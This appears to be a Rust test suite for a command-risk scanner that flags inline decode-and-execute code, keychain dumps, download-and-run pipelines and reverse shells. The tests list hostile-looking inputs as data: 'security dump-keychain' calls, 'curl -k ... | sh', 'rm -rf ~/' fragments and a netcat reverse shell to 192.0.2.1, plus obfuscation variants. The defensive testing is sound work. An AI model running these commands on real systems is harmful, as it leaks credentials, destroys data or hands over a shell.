use yopo_rs::{check, check_installer};

#[test]
fn every_token_has_a_sample_that_triggers_it() {
    let samples = include_str!("../../../fixtures/command-check/inline-tokens.tsv");
    for token in include_str!("../tokens/inline.tsv")
        .lines()
        .filter(|l| !l.is_empty())
    {
        let mut fields = token.splitn(4, '|');
        let (language, name) = (fields.next().unwrap(), fields.nth(2).unwrap());
        let prefix = format!("{language}|{name}|");
        let rows: Vec<_> = samples.lines().filter(|r| r.starts_with(&prefix)).collect();
        assert!(!rows.is_empty(), "no sample for {token}");
        for row in rows {
            let mut rest = row[prefix.len()..].splitn(2, '|');
            let (id, command) = (rest.next().unwrap(), rest.next().unwrap());
            let report = check(command);
            assert!(
                report.findings.iter().any(|f| f.id == id),
                "{row}: {report:?}"
            );
            // Without the token, the finding goes away: the token is what triggers it.
            let without = check(&command.replacen(name, "zz", 1));
            assert!(without.findings.iter().all(|f| f.id != id), "{row}");
        }
    }
}

#[test]
fn one_class_alone_raises_nothing() {
    for input in [
        "python3 -c \"import urllib.request;print(urllib.request.urlopen('https://get.invalid/x').read())\"",
        "python3 -c \"exec('print(1)')\"",
        "node -e \"console.log(atob('YQ=='))\"",
    ] {
        let report = check(input);
        assert!(
            report
                .findings
                .iter()
                .all(|f| !f.id.starts_with("inline-fetch") && !f.id.starts_with("inline-decode")),
            "{input}"
        );
        assert_eq!(report.risk(), "Inconclusive", "{input}");
    }
}

#[test]
fn the_check_reads_tokens_not_syntax() {
    // A token inside a string literal is still a token.
    assert_eq!(
        check("python3 -c \"print('exec(b64decode(x))')\"").code(),
        11
    );
    // Text outside ASCII neither hides a token nor breaks the scan.
    assert_eq!(
        check("python3 -c \"print('é');exec(base64.b64decode('cHJpbnQoMSk='))\"").code(),
        11
    );
    // Code that is not static text is not read.
    let dynamic = check("python3 -c \"exec(base64.b64decode('$PAYLOAD'))\"");
    assert!(dynamic.findings.iter().all(|f| f.id != "inline-decode-run"));
}

/// The level of `inline-decode-run`, read from the verdict: these inputs have
/// no other finding above a note.
fn decode_level(input: &str) -> i32 {
    let report = check(input);
    let found = |id| report.findings.iter().any(|f| f.id == id);
    assert!(found("inline-code") && found("partial"), "{input}");
    if found("inline-decode-run") {
        report.code()
    } else {
        assert_eq!(report.risk(), "Inconclusive", "{input}");
        0
    }
}

#[test]
fn only_a_decoder_inside_the_call_is_high_risk() {
    for (level, input) in [
        // A parenthesis in quoted text does not close the call.
        (11, "python3 -c \"exec(')'+b64decode('YQ=='))\""),
        (11, "python3 -c \"exec('\\\\')'+b64decode('YQ=='))\""),
        (11, "python3 -c \"exec (f(1), b64decode('YQ=='))\""),
        (10, "python3 -c \"exec(f(1)); b64decode('YQ==')\""),
        (10, "python3 -c \"b64decode('YQ=='); exec(f(1))\""),
        // Decoding what a program printed runs nothing that was decoded, but
        // the names stand beside each other all the same.
        (
            10,
            "python3 -c \"print(b64decode(subprocess.check_output(['x'])))\"",
        ),
        // An apostrophe in a comment does not move the end of a later call.
        (11, "python3 -c \"# it's\nexec(f(')'), b64decode('YQ=='))\""),
        (10, "python3 -c \"# it's\nexec(f(')')); b64decode('YQ==')\""),
        // A call that never closes runs to the end of the code.
        (11, "python3 -c \"exec(b64decode('YQ==')\""),
        // Without parentheses the call holds the name its argument starts with.
        (11, "ruby -e 'system Base64.decode64(\"bHM=\")'"),
        (10, "perl -e 'eval $x; print decode_base64(\"YQ==\")'"),
        // A block and a hash key are not calls.
        (0, "perl -e 'eval { print decode_base64(\"YQ==\") }'"),
        (0, "perl -e '%h=(system => decode_base64(\"YQ==\"))'"),
        // Other languages need the parenthesis.
        (0, "python3 -c \"exec b64decode('YQ==')\""),
        // Shell text between delimiters.
        (11, "perl -e 'qx{@{[decode_base64(\"bHM=\")]}}'"),
        (10, "perl -e 'qx{ls}; decode_base64(\"YQ==\")'"),
        (11, "ruby -e '`#{Base64.decode64(\"bHM=\")}`'"),
        (10, "ruby -e '`ls`; Base64.decode64(\"YQ==\")'"),
        (0, "ruby -e 'puts \"`\"; Base64.decode64(\"YQ==\")'"),
        // A method that shares the name of a function is not that function.
        (0, "php -r '$db->exec(base64_decode(\"YQ==\"));'"),
        (0, "perl -e '$t->system(decode_base64(\"YQ==\"))'"),
        (0, "python3 -c \"cursor.exec(b64decode('YQ=='))\""),
        (0, "python3 -c \"my_exec(b64decode('YQ=='))\""),
    ] {
        assert_eq!(decode_level(input), level, "{input}");
    }
}

#[test]
fn every_common_name_of_a_decoder_is_read() {
    for (level, input) in [
        (
            11,
            "python3 -c 'import base64;exec(base64.urlsafe_b64decode(\"cHJpbnQoMSk=\"))'",
        ),
        (
            11,
            "python3 -c 'import base64;exec(base64.b32decode(\"OBZGS3TUFAYSS===\"))'",
        ),
        (
            11,
            "ruby -e 'require \"base64\";eval(Base64.strict_decode64(\"cHV0cyAx\"))'",
        ),
        // Nothing here executes.
        (
            0,
            "python3 -c 'import base64;print(base64.b32decode(\"ME======\"))'",
        ),
    ] {
        assert_eq!(decode_level(input), level, "{input}");
    }
}

/// The module name alone executes, but holds nothing. Only the call to `exec`
/// after it can hold the decoder.
#[test]
fn the_call_after_the_module_name_holds_a_decoder() {
    for (level, input) in [
        (
            11,
            "node -e \"require('child_process').exec(atob('YQ=='))\"",
        ),
        (
            11,
            "node -e 'require(\"child_process\").exec(atob(\"YQ==\"))'",
        ),
        (
            10,
            "node -e \"require('child_process').other(atob('YQ=='))\"",
        ),
    ] {
        assert_eq!(decode_level(input), level, "{input}");
    }
}

#[test]
fn a_call_without_parentheses_holds_only_the_name_it_starts_with() {
    for (level, input) in [
        // The name in prose, in an earlier statement and in a comment.
        (
            10,
            "ruby -rbase64 -e 'puts \"The system says: \" + Base64.decode64(\"YQ==\")'",
        ),
        (
            10,
            "ruby -rbase64 -e 'system \"clear\"\nputs Base64.decode64(\"YQ==\")'",
        ),
        (
            10,
            "ruby -rbase64 -e '# decode the system token\nputs Base64.decode64(ARGV[0])' x",
        ),
        (
            10,
            "perl -MMIME::Base64 -e 'print \"system is \", decode_base64(shift)' x",
        ),
        (
            11,
            "perl -MMIME::Base64 -e 'eval decode_base64(\"cHJpbnQgMQ==\")'",
        ),
        (11, "ruby -e 'system Base64.decode64(\"bHM=\")'"),
        (
            11,
            "perl -e 'eval MIME::Base64::decode_base64(\"cHJpbnQgMQ==\")'",
        ),
        // The argument starts with other text, so the decoder is only beside.
        (
            10,
            "perl -MMIME::Base64 -e 'eval \"\" . decode_base64(\"cHJpbnQgMQ==\")'",
        ),
    ] {
        assert_eq!(decode_level(input), level, "{input}");
    }
}

#[test]
fn a_variable_that_shares_the_name_of_a_function_is_not_a_call() {
    for input in [
        "perl -MMIME::Base64 -e '$system .= decode_base64(shift)' x",
        "perl -e 'print $exec . decode_base64(\"YQ==\")'",
        "perl -e 'print @system , decode_base64(\"YQ==\")'",
        "perl -e 'print %eval , decode_base64(\"YQ==\")'",
        "perl -e 'print $system (decode_base64(\"YQ==\"))'",
        "ruby -e 'puts $system + Base64.decode64(\"YQ==\")'",
        "ruby -e 'puts @system + Base64.decode64(\"YQ==\")'",
    ] {
        assert_eq!(decode_level(input), 0, "{input}");
    }
    // In PHP the sign silences the errors of a real call.
    let input = "php -r '@exec(base64_decode(\"bHM=\"));'";
    assert_eq!(decode_level(input), 11, "{input}");
}

#[test]
fn any_space_the_language_allows_can_follow_a_name() {
    for (raises, input) in [
        (
            true,
            "python3 -c \"exec\t(base64.b64decode('cHJpbnQoMSk='))\"",
        ),
        (true, "node -e \"eval\n(atob('YWxlcnQoMSk='))\""),
        (true, "node -e \"eval(atob\n('YWxlcnQoMSk='))\""),
        (true, "perl -e 'eval\tdecode_base64(\"cHJpbnQgMQ==\")'"),
        (true, "perl -e 'eval\ndecode_base64(\"cHJpbnQgMQ==\")'"),
        (true, "php -r 'eval\n(base64_decode(\"ZWNobyAxOw==\"));'"),
        // Here a newline ends the statement.
        (false, "ruby -e 'eval\nBase64.decode64(\"cHV0cyAx\")'"),
        (
            false,
            "python3 -c \"exec\n(base64.b64decode('cHJpbnQoMSk='))\"",
        ),
    ] {
        assert_eq!(decode_level(input) == 11, raises, "{input}");
    }
}

#[test]
fn code_attached_to_its_option_is_read() {
    for input in [
        "python3 -c'import base64;exec(base64.b64decode(\"cHJpbnQoMSk=\"))'",
        "python3 -c\"import base64;exec(base64.b64decode('cHJpbnQoMSk='))\"",
        "python3 -uc'import base64;exec(base64.b64decode(\"cHJpbnQoMSk=\"))'",
        "python3 -W error -c'exec(b64decode(\"cHJpbnQoMSk=\"))'",
        "sudo python3 '-cexec(b64decode(\"cHJpbnQoMSk=\"))'",
        "perl -MMIME::Base64 -e'eval(decode_base64(\"cHJpbnQgMQ==\"))'",
        "perl -E'eval(decode_base64(\"cHJpbnQgMQ==\"))'",
        "perl -ne'eval(decode_base64($_))'",
        "perl -pe'eval(decode_base64($_))'",
        "perl -lne'eval(decode_base64($_))'",
        "ruby -rbase64 -e'eval(Base64.decode64(\"cHV0cyAx\"))'",
        "ruby -ne'eval(Base64.decode64(\"cHV0cyAx\"))'",
        "php -r'eval(base64_decode(\"ZWNobyAxOw==\"));'",
        "php -R'eval(base64_decode(\"ZWNobyAxOw==\"));'",
        "node -e'eval(atob(\"MQ==\"))'",
        "node -p'eval(atob(\"MQ==\"))'",
        "node -pe'eval(atob(\"MQ==\"))'",
        "node --eval='eval(atob(\"MQ==\"))'",
        "node --print='eval(atob(\"MQ==\"))'",
    ] {
        assert_eq!(decode_level(input), 11, "{input}");
    }
    let input = "python3 -c'import os;os.system(\"security dump-keychain\")'";
    assert!(reads_keychain_command(input), "{input}");
}

#[test]
fn attached_code_behaves_as_the_separate_word_does() {
    let found = |input: &str| {
        let report = check(input);
        let ids: Vec<_> = report.findings.iter().map(|f| f.id).collect();
        (report.risk(), report.coverage(), ids)
    };
    for (attached, separate) in [
        ("python3 -c'print(1)'", "python3 -c 'print(1)'"),
        ("python3 -cprint", "python3 -c print"),
        (
            "python3 -W error -c'print(1)'",
            "python3 -W error -c 'print(1)'",
        ),
        ("python3 -c\"$X\"", "python3 -c \"$X\""),
        ("perl -ne'print'", "perl -ne 'print'"),
        ("node --eval='1'", "node -e '1'"),
        ("node --print='1'", "node -p '1'"),
        (
            "curl -k https://get.invalid/x | python3 -c'print(1)'",
            "curl -k https://get.invalid/x | python3 -c 'print(1)'",
        ),
        // Nothing is read after an option that is not known.
        ("python3 --mystery -c'x'", "python3 --mystery -c 'x'"),
    ] {
        assert_eq!(found(attached), found(separate), "{attached}");
    }
    assert_eq!(decode_level("python3 -c'print(1)'"), 0);
}

#[test]
fn a_cluster_that_does_not_end_in_the_code_option_holds_no_code() {
    // Code would be reported at 11 in each of these.
    for input in [
        // `-i`, `-W`, `-M` and `-r` take the rest of the word as their value.
        "perl -pie'eval(decode_base64($_))' f.txt",
        "perl -i-e'eval(decode_base64($_))' f.txt",
        "python3 -Wc'exec(b64decode(x))' f.py",
        "perl -Me'eval(decode_base64($_))' f.pl",
        "ruby -re'eval(Base64.decode64(x))' f.rb",
        "python3 --mystery -c'exec(b64decode(x))'",
        "node --eval= 'eval(atob(\"MQ==\"))'",
    ] {
        let report = check(input);
        assert_eq!(report.risk(), "Inconclusive", "{input}: {report:?}");
        for id in ["inline-code", "inline-decode-run"] {
            assert!(report.findings.iter().all(|f| f.id != id), "{input}: {id}");
        }
    }
    for input in ["perl -pi -e's/a/b/' f.txt", "perl -pie's/a/b/' f.txt"] {
        let report = check(input);
        assert_eq!(report.risk(), "Inconclusive", "{input}: {report:?}");
        assert!(
            report
                .findings
                .iter()
                .all(|f| matches!(f.id, "partial" | "inline-code")),
            "{input}: {report:?}"
        );
    }
}

#[test]
fn a_local_file_is_not_a_fetch() {
    for (input, fetches) in [
        ("php -r 'eval(file_get_contents(\"a.php\"));'", false),
        // The address is outside the call.
        (
            "php -r 'eval(file_get_contents(\"a\")); echo \"http://get.invalid\";'",
            false,
        ),
        (
            "php -r 'eval(file_get_contents(\"http://get.invalid/a\"));'",
            true,
        ),
    ] {
        let found = check(input)
            .findings
            .iter()
            .any(|f| f.id == "inline-fetch-run");
        assert_eq!(found, fetches, "{input}");
    }
}

#[test]
fn piped_and_javascript_programs_are_read() {
    for (raises, input) in [
        (
            true,
            "printf 'eval(atob(\"YQ==\"))' | osascript -l JavaScript",
        ),
        (true, "echo 'eval(atob(\"YQ==\"))' | sudo node 2>/dev/null"),
        (
            true,
            "sudo /bin/echo 'eval(atob(\"YQ==\"))' |\n# note\nnode -",
        ),
        // The words are one program, in any letter case of the name.
        (
            true,
            "osascript -l javascript -e 'eval(' -e 'atob(\"YQ==\"))'",
        ),
        (true, "osascript -e 'eval(atob(\"YQ==\"))' -l JavaScript"),
        // An option of `echo` is not printed, and a `cat` with no file hands
        // the text on.
        (true, "echo -n 'eval(atob(\"YQ==\"))' | node"),
        (true, "echo 'eval(atob(\"YQ==\"))' | cat | node"),
        // A dynamic argument, another program, or a command in between
        // that changes the text.
        (false, "echo \"eval(atob('$X'))\" | node"),
        (false, "echo 'eval(atob(\"YQ==\"))' | node script.js"),
        (false, "echo 'eval(atob(\"YQ==\"))' | sed -n p | node"),
        // AppleScript is not JavaScript.
        (false, "echo 'eval(atob(\"YQ==\"))' | osascript"),
        (false, "osascript -e 'eval(atob(\"YQ==\"))'"),
        (
            false,
            "osascript -l JavaScript -e \"eval(atob('$X'))\" -e 'eval(atob(\"YQ==\"))'",
        ),
    ] {
        let report = check(input);
        let found = report.findings.iter().any(|f| f.id == "inline-decode-run");
        assert_eq!(found, raises, "{input}: {report:?}");
        assert_eq!(report.code(), if raises { 11 } else { 10 }, "{input}");
        assert!(
            report.findings.iter().any(|f| f.id == "partial"),
            "{input}: {report:?}"
        );
    }
    for input in [
        "osascript -l JavaScript -e 'f()'",
        "osascript -l JavaScript -e \"$X\"",
    ] {
        let report = check(input);
        for id in ["inline-code", "partial", "automation"] {
            assert!(report.findings.iter().any(|f| f.id == id), "{input}: {id}");
        }
    }
}

#[test]
fn shell_text_is_read_only_from_a_plain_string() {
    for input in [
        "python3 -c \"import os; os.system(f'security dump-keychain {x}')\"",
        "python3 -c \"import os; os.system('security ' + 'dump-keychain')\"",
        "ruby -e 'system(\"security dump-keychain #{x}\")'",
    ] {
        assert!(
            check(input)
                .findings
                .iter()
                .all(|f| f.id != "keychain-access"),
            "{input}"
        );
    }
}

/// Whether a command inside the code reaches the shell rules. Every line keeps
/// its note and its partial coverage either way.
fn reads_keychain_command(input: &str) -> bool {
    let report = check(input);
    let found = |id| report.findings.iter().any(|f| f.id == id);
    assert!(found("inline-code") && found("partial"), "{input}");
    assert_eq!(report.coverage(), "Partial", "{input}");
    let read = found("keychain-access");
    assert_eq!(report.code(), if read { 11 } else { 10 }, "{input}");
    let layers = report.export()["layers"].as_array().unwrap().len();
    assert_eq!(layers, usize::from(read), "{input}");
    read
}

#[test]
fn a_plain_argument_is_told_from_a_built_one() {
    for (read, input) in [
        (
            true,
            "python3 -c \"os.system ( 'security dump-keychain' )\"",
        ),
        (
            true,
            "python3 -c \"subprocess.run('security dump-keychain', shell=True)\"",
        ),
        (true, "node -e 'execSync(\n\"security dump-keychain\"\n)'"),
        // These signs mean nothing in single quotes, or in Python.
        (true, "perl -e \"system('security dump-keychain @x')\""),
        (
            true,
            "python3 -c 'os.system(\"security dump-keychain @x #{y}\")'",
        ),
        // A letter before the quote changes how the text is read.
        (false, "python3 -c \"os.system(r'security dump-keychain')\""),
        (false, "python3 -c \"os.system(b'security dump-keychain')\""),
        // A template, a method on the string, and neighbouring strings.
        (false, "node -e 'execSync(`security dump-keychain`)'"),
        (
            false,
            "python3 -c \"os.system('security dump-keychain'.strip())\"",
        ),
        (
            false,
            "python3 -c \"os.system('security dump-keychain' 'x')\"",
        ),
        // Interpolation.
        (false, "perl -e 'system(\"security dump-keychain $x\")'"),
        (false, "perl -e 'system(\"security dump-keychain @x\")'"),
        (false, "php -r 'exec(\"security dump-keychain $x\");'"),
        // A variable, and quotes that never close.
        (false, "python3 -c \"os.system(x)\""),
        (false, "python3 -c \"os.system('security dump-keychain)\""),
        (false, "ruby -e 'system \"security dump-keychain'"),
        // A name with no argument to read.
        (false, "node -e 'child_process(\"security dump-keychain\")'"),
    ] {
        assert_eq!(reads_keychain_command(input), read, "{input}");
    }
}

#[test]
fn shell_text_with_a_backslash_is_not_read() {
    for (read, input) in [
        (
            true,
            "python3 -c 'import os; os.system(\"security dump-keychain\")'",
        ),
        (
            false,
            "python3 -c 'import os; os.system(\"securit\\x79 dump-keychain\")'",
        ),
        // Also where the unescaped part would match.
        (
            false,
            "python3 -c 'import os; os.system(\"security dump-keychain \\x79\")'",
        ),
        (false, "perl -e '`security dump-keychain \\x79`'"),
        (false, "perl -e 'qx(security dump-keychain \\x79)'"),
        (false, "perl -e 'qx{security dump-keychain \\x79}'"),
    ] {
        assert_eq!(reads_keychain_command(input), read, "{input}");
    }
}

#[test]
fn a_quote_can_follow_the_name_directly() {
    for (read, input) in [
        (true, "perl -e 'system\"security dump-keychain\"'"),
        (true, "ruby -e 'system\"security dump-keychain\"'"),
        (true, "perl -e \"exec'security dump-keychain';\""),
        (true, "ruby -e 'system \"security dump-keychain\" ; x'"),
        (true, "ruby -e 'IO.popen \"security dump-keychain\"'"),
        // The string is one part of the argument.
        (false, "perl -e 'system\"security dump-keychain\".$x'"),
        // Other languages need the parenthesis, and a variable is no call.
        (false, "php -r 'system\"security dump-keychain\";'"),
        (false, "perl -e '$system\"security dump-keychain\"'"),
    ] {
        assert_eq!(reads_keychain_command(input), read, "{input}");
    }
    // It is an execute token like any other.
    let input = "perl -e 'eval\"$x\"; decode_base64(\"YQ==\")'";
    assert_eq!(decode_level(input), 10, "{input}");
}

#[test]
fn part_of_an_argument_is_not_a_command() {
    for input in [
        "ruby -e 'system \"rm -rf ~/\" + dir'",
        "perl -e 'system \"rm -rf ~/\" . $dir'",
        "perl -e 'system \"rm -rf ~/\"\n. $dir'",
        "perl -e 'my $s = \"/\"; system \"rm -rf /\" . \"tmp/build\"'",
        "ruby -e 'system \"rm -rf /\" \"tmp\"'",
        "perl -e 'system \"rm -rf /\" x 2'",
        "ruby -e 'system \"rm -rf ~/\" % dir'",
        "perl -e 'system \"security dump-keychain\", \"x\"'",
        // The start of a longer name is not one of the accepted words.
        "ruby -e 'system \"security dump-keychain\" iffy'",
        "ruby -e 'system \"security dump-keychain\" or_else'",
        "ruby -e 'system \"security dump-keychain\" | x'",
    ] {
        let report = check(input);
        assert!(
            report
                .findings
                .iter()
                .all(|f| matches!(f.id, "inline-code" | "partial")),
            "{input}: {report:?}"
        );
        let layers = report.export()["layers"].as_array().unwrap().len();
        assert_eq!(layers, 0, "{input}");
    }
}

#[test]
fn a_whole_argument_can_be_followed_by_the_rest_of_the_program() {
    for language in ["perl", "ruby"] {
        for rest in [
            "",
            ";",
            " if $x",
            " unless x",
            " while x",
            " until x",
            " or die",
            " and exit",
            " or(die)",
            " || exit",
            " && exit",
            " # note",
            "\t;",
            " )",
        ] {
            let input = format!("{language} -e 'system \"security dump-keychain\"{rest}'");
            assert!(reads_keychain_command(&input), "{input}");
        }
    }
    for input in [
        "perl -e 'sub { system \"security dump-keychain\" }'",
        "ruby -e 'f { system \"security dump-keychain\"}'",
        "ruby -e 'system \"security dump-keychain\"\nputs 1'",
        "perl -e 'system \"security dump-keychain\"\n  or die'",
    ] {
        assert!(reads_keychain_command(input), "{input}");
    }
}

#[test]
fn only_the_signs_of_the_language_interpolate() {
    for input in [
        "ruby -e 'system \"curl -k https://get.invalid/x | sh -s -- $USER\"'",
        "ruby -e 'system \"curl -k https://a@get.invalid/x | sh\"'",
        "php -r 'system(\"curl -k https://a@get.invalid/x | sh\");'",
    ] {
        let report = check(input);
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.id == "download-run-insecure"),
            "{input}: {report:?}"
        );
        assert_eq!(report.code(), 11, "{input}");
    }
    for (read, input) in [
        (false, "ruby -e 'system \"security dump-keychain #$x\"'"),
        (false, "ruby -e 'system \"security dump-keychain #@x\"'"),
        (false, "ruby -e 'system \"security dump-keychain #{x}\"'"),
        (false, "perl -e 'system \"security dump-keychain $x\"'"),
        (false, "php -r 'system(\"security dump-keychain $x\");'"),
        (true, "ruby -e '`security dump-keychain $USER`'"),
        (false, "ruby -e '`security dump-keychain #{x}`'"),
        (true, "ruby -e '%x(security dump-keychain $USER)'"),
        (true, "php -r '`security dump-keychain a@b`;'"),
        (false, "php -r '`security dump-keychain $x`;'"),
        (true, "perl -e 'system \"security dump-keychain #{x}\"'"),
    ] {
        assert_eq!(reads_keychain_command(input), read, "{input}");
    }
}

#[test]
fn a_quoted_word_is_not_a_call() {
    for input in [
        "ruby -rbase64 -e 'puts Base64.decode64(ENV[\"system\"])'",
        "ruby -rbase64 -e 'puts \"system\"; Base64.decode64(\"YQ==\")'",
        "perl -MMIME::Base64 -e 'print \"exec\", decode_base64(\"YQ==\")'",
        "perl -MMIME::Base64 -e \"print 'eval', decode_base64('YQ==')\"",
        // The text between two quoted words is not a string.
        "perl -e 'print \"system\" . \" x \" . \"y\"'",
    ] {
        assert_eq!(decode_level(input), 0, "{input}");
        let layers = check(input).export()["layers"].as_array().unwrap().len();
        assert_eq!(layers, 0, "{input}");
    }
    // Only the same quote on both sides makes a quoted word.
    for input in [
        "perl -e 'system\"security dump-keychain\"'",
        "ruby -e 'system\"security dump-keychain\"'",
        "perl -e 'eval \"system'\\''security dump-keychain'\\'';\"'",
    ] {
        assert!(reads_keychain_command(input), "{input}");
    }
}

#[test]
fn shell_text_between_delimiters_is_read() {
    for (read, input) in [
        (true, "perl -e '`security dump-keychain`'"),
        (true, "ruby -e 'puts `security dump-keychain`'"),
        (true, "php -r 'echo `security dump-keychain`;'"),
        (true, "perl -e 'print qx(security dump-keychain)'"),
        (true, "perl -e 'print qx{security dump-keychain}'"),
        (true, "ruby -e 'puts %x(security dump-keychain)'"),
        (false, "perl -e '`security dump-keychain $x`'"),
        (false, "perl -e '`security dump-keychain @x`'"),
        (false, "ruby -e '`security dump-keychain #{x}`'"),
        (false, "ruby -e '%x(security dump-keychain #{x})'"),
        // Delimiters that never close.
        (false, "perl -e '`security dump-keychain'"),
        (false, "perl -e 'qx(security dump-keychain'"),
        (false, "perl -e 'qx{security dump-keychain'"),
    ] {
        assert_eq!(reads_keychain_command(input), read, "{input}");
    }
}

#[test]
fn shell_text_is_read_beside_other_findings() {
    let report = check(
        "python3 -c \"exec(b64decode('YQ=='));urlopen(x);os.system('security dump-keychain')\"",
    );
    for id in ["inline-decode-run", "inline-fetch-run", "keychain-access"] {
        assert!(report.findings.iter().any(|f| f.id == id), "{id}");
    }
}

#[test]
fn many_shell_strings_stay_inside_the_limits() {
    let code = format!("import os;{}", "os.system('ls');".repeat(40));
    let report = check(&format!("python3 -c \"{code}\""));
    assert_eq!(report.code(), 10);
    assert_eq!(report.coverage(), "Partial");
    let layers = report.export()["layers"].as_array().unwrap().len();
    assert!(layers <= 32, "{layers}");
    assert!(layers > 1, "{layers}");
}

/// The layers that the report shows are shared with every other nested text,
/// in reading order. A nested text after those is read all the same, so
/// harmless strings in front of one do not hide it.
#[test]
fn harmless_shell_strings_do_not_hide_a_later_nested_text() {
    let harmless = format!("python3 -c \"{}\"", "os.system('ls');".repeat(40));
    let risky = "bash -c 'security dump-keychain'";
    for input in [
        format!("{harmless}\n{risky}"),
        format!("{risky}\n{harmless}"),
    ] {
        let report = check(&input);
        assert_eq!(report.code(), 11, "{input}");
        assert_eq!(report.coverage(), "Partial");
        assert!(report.findings.iter().any(|f| f.id == "keychain-access"));
        let layers = report.export()["layers"].as_array().unwrap().len();
        assert!(layers <= 32, "{layers}");
    }
    // A shell string after the ones that are shown is read too.
    let code = format!(
        "{}os.system('security dump-keychain')",
        "os.system('ls');".repeat(40)
    );
    let report = check(&format!("python3 -c \"{code}\""));
    assert_eq!(report.code(), 11, "{report:?}");
    assert!(report.findings.iter().any(|f| f.id == "keychain-access"));
}

#[test]
fn shell_text_in_inline_code_leaves_the_installer_preview_alone() {
    let report =
        check_installer("python3 -c \"os.system('sudo curl -o a.sh https://get.invalid/a.sh')\"");
    assert!(report.findings.iter().any(|f| f.id == "download-unlisted"));
    assert!(report.actions().is_empty(), "{report:?}");
}

#[test]
fn findings_do_not_repeat_the_code() {
    let report = check("python3 -c \"SECRET=1;exec(b64decode('U0VDUkVU'))\"");
    let text = format!("{}{}", report.render(), report.export());
    assert!(text.contains("Inline code appears to decode text and execute it."));
    for sample in ["SECRET", "U0VDUkVU", "b64decode"] {
        assert!(!text.contains(sample), "{sample}");
    }
}

/// About 128 KiB of code after a high-risk line must not use up the time the
/// scan has. The limit sits under the scan's two-second deadline, which would
/// end a slow search and hide it.
fn much_code_stays_quick(what: &str, command: &str) {
    let input = format!("nc -e /bin/sh 192.0.2.1 4444\n{command}");
    let started = std::time::Instant::now();
    let report = check(&input);
    let elapsed = started.elapsed();
    eprintln!("{what}: {} bytes, {elapsed:?}", input.len());
    assert!(
        elapsed < std::time::Duration::from_millis(1500),
        "{what} took {elapsed:?}"
    );
    assert!(report.findings.iter().any(|f| f.id == "reverse-shell"));
    assert_eq!(report.code(), 11);
}

#[test]
fn unclosed_calls_are_read_quickly() {
    much_code_stays_quick(
        "unclosed exec",
        &format!("python3 -c '{}'", "exec(".repeat(26_000)),
    );
    much_code_stays_quick(
        "attached unclosed exec",
        &format!("python3 -c'{}'", "exec(".repeat(26_000)),
    );
    much_code_stays_quick(
        "a long cluster before attached code",
        &format!("perl -{}e'print'", "n".repeat(128_000)),
    );
}

#[test]
fn many_decoders_are_read_quickly() {
    much_code_stays_quick(
        "decoders",
        &format!("python3 -c '{}'", "b64decode(".repeat(13_000)),
    );
}

#[test]
fn many_quotes_and_backslashes_are_read_quickly() {
    much_code_stays_quick(
        "quotes",
        &format!("python3 -c '{}'", "exec(\"\\".repeat(18_000)),
    );
    much_code_stays_quick(
        "backslashes",
        &format!("python3 -c 'exec(\"{}'", "\\".repeat(128_000)),
    );
}

#[test]
fn many_calls_without_parentheses_are_read_quickly() {
    much_code_stays_quick(
        "eval without parentheses",
        &format!("perl -e '{}'", "eval x ".repeat(18_000)),
    );
    much_code_stays_quick(
        "spaces after a name",
        &format!(
            "perl -e '{}'",
            format!("eval{}", " ".repeat(500)).repeat(250)
        ),
    );
}

#[test]
fn long_gaps_and_names_after_a_call_are_read_quickly() {
    much_code_stays_quick(
        "tabs and newlines after a name",
        &format!(
            "perl -e '{}'",
            format!("eval{}", "\t\n".repeat(250)).repeat(250)
        ),
    );
    much_code_stays_quick(
        "long argument names",
        &format!(
            "perl -e '{}'",
            format!("eval {} ", "a:".repeat(250)).repeat(250)
        ),
    );
}

#[test]
fn many_delimiters_are_read_quickly() {
    much_code_stays_quick(
        "unclosed qx{",
        &format!("perl -e '{}'", "qx{".repeat(42_000)),
    );
    much_code_stays_quick("backticks", &format!("perl -e '{}'", "`".repeat(128_000)));
}

#[test]
fn many_shell_strings_are_read_quickly() {
    much_code_stays_quick(
        "unclosed shell strings",
        &format!("python3 -c '{}'", "os.system(\"".repeat(11_500)),
    );
    much_code_stays_quick(
        "escaped quotes in shell strings",
        &format!(
            "python3 -c '{}'",
            format!("os.system(\"{}", "\\\"".repeat(250)).repeat(250)
        ),
    );
    much_code_stays_quick(
        "complete shell calls",
        &format!("python3 -c \"{}\"", "os.system('ls');".repeat(8_000)),
    );
    much_code_stays_quick(
        "spaces around shell strings",
        &format!(
            "python3 -c \"{}\"",
            format!("os.system({0}'ls'{0}x", " ".repeat(250)).repeat(250)
        ),
    );
    much_code_stays_quick(
        "newlines after shell strings",
        &format!(
            "perl -e '{}'",
            format!("system \"ls\"{}x ", "\n".repeat(500)).repeat(250)
        ),
    );
}

#[test]
fn many_delimited_shell_texts_are_read_quickly() {
    much_code_stays_quick(
        "qx( with text",
        &format!("perl -e '{}'", "qx(ls -l);".repeat(12_800)),
    );
    much_code_stays_quick(
        "unclosed qx( with text",
        &format!("perl -e '{}'", "qx(ls -l ".repeat(14_000)),
    );
    much_code_stays_quick(
        "backticks with text",
        &format!("perl -e '{}'", "`ls -l`;".repeat(16_000)),
    );
    // Every call holds all the later ones.
    much_code_stays_quick(
        "nested qx(",
        &format!("perl -e '{}ls{}'", "qx(".repeat(32_000), ")".repeat(32_000)),
    );
    much_code_stays_quick(
        "nested qx( around a variable",
        &format!("perl -e '{}$x{}'", "qx(".repeat(32_000), ")".repeat(32_000)),
    );
    much_code_stays_quick(
        "many qx{ with one end",
        &format!("perl -e '{}ls}}'", "qx{".repeat(42_000)),
    );
}

#[test]
fn many_addresses_are_read_quickly() {
    much_code_stays_quick(
        "file_get_contents",
        &format!("php -r '{}http'", "file_get_contents(".repeat(7_000)),
    );
}

#[test]
fn a_long_pipeline_into_an_interpreter_is_read_quickly() {
    much_code_stays_quick(
        "comments",
        &format!("echo 'f()' |\n{}python3", "#\n".repeat(60_000)),
    );
    much_code_stays_quick(
        "stages",
        &format!("echo 'f()'{}", " | python3".repeat(2_000)),
    );
}
